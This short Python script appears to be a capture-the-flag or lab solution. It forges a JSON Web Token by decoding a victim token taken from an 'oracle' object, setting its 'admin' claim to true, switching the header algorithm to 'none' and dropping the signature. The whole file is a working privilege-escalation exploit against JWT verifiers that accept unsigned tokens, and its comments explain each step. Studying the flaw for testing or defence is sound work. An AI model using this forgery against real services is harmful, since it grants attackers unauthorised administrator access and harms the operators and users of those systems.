import base64
import json


def read_part(part: str) -> dict:
    padding = "=" * (-len(part) % 4)
    return json.loads(base64.urlsafe_b64decode(part + padding))


def write_part(data: dict) -> str:
    text = json.dumps(data).encode("utf-8")
    return base64.urlsafe_b64encode(text).rstrip(b"=").decode("ascii")


def forge(oracle) -> str:
    info = oracle.info()
    header, payload, signature = info["token"].split(".")

    # Keep the user's claims and change only the one that matters.
    claims = read_part(payload)
    claims["admin"] = True

    # Say that this token has no signature, then leave the signature part empty.
    # The last dot stays, because a token always has three parts.
    new_header = write_part({"alg": "none", "typ": "JWT"})
    return new_header + "." + write_part(claims) + "."
